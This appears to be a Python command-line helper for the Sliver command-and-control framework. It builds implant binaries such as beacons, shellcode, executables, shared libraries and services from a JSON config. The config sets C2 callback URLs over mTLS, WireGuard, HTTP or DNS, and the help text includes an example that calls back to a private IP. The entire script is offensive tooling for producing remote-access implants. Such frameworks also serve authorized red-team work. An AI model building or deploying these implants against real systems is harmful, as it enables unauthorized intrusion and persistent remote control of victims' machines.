#!/usr/bin/env python3
"""Generate a new implant binary from a JSON config."""

import argparse, asyncio, base64, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from google.protobuf.json_format import MessageToDict, ParseDict
from tools._client import get_client

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

def build_parser():
    p = argparse.ArgumentParser(
        description="Generate a new implant binary.",
        epilog="""Example config JSON:
  {"IsBeacon":true,"GOOS":"linux","GOARCH":"amd64","Name":"my_beacon",
   "C2":[{"Options":"mtls://10.0.0.1:8888","Priority":0}],
   "Format":2,"BeaconInterval":30000000000,"BeaconJitter":5000000000}

Format: SHARED_LIB=0 SHELLCODE=1 EXECUTABLE=2 SERVICE=3 EXTERNAL=4
C2 Options schemes: mtls:// wg:// http:// https:// dns://""",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    cfg = p.add_mutually_exclusive_group(required=True)
    cfg.add_argument("--config-json", help="ImplantConfig as inline JSON string")
    cfg.add_argument("--config-file", help="Path to JSON file containing ImplantConfig")
    p.add_argument("--output", default=None, help="Save generated binary to this path (default: print metadata only)")
    return p

async def run(args):
    from sliver.protobuf import client_pb2
    if args.config_json:
        cfg_dict = json.loads(args.config_json)
    else:
        with open(args.config_file) as f:
            cfg_dict = json.load(f)
    for c2 in cfg_dict.get("C2", []):
        if c2.get("URL") and not c2.get("Options"):
            c2["Options"] = c2.pop("URL")
    if isinstance(cfg_dict.get("Format"), str):
        fmt_map = {"SHARED_LIB": 0, "SHELLCODE": 1, "EXECUTABLE": 2, "SERVICE": 3, "EXTERNAL": 4}
        cfg_dict["Format"] = fmt_map.get(cfg_dict["Format"].upper(), 2)
    config = ParseDict(cfg_dict, client_pb2.ImplantConfig())
    client = await get_client(args.config) if args.config else await get_client()
    result = await client.generate_implant(config)
    d = _pb(result)
    if result.File and result.File.Data:
        if args.output:
            with open(args.output, "wb") as f:
                f.write(result.File.Data)
            d["File"]["Data"] = f"<saved to {args.output}, {len(result.File.Data)} bytes>"
        else:
            d["File"]["Data"] = f"<{len(result.File.Data)} bytes — use --output FILE to save>"
    print(json.dumps(d, indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
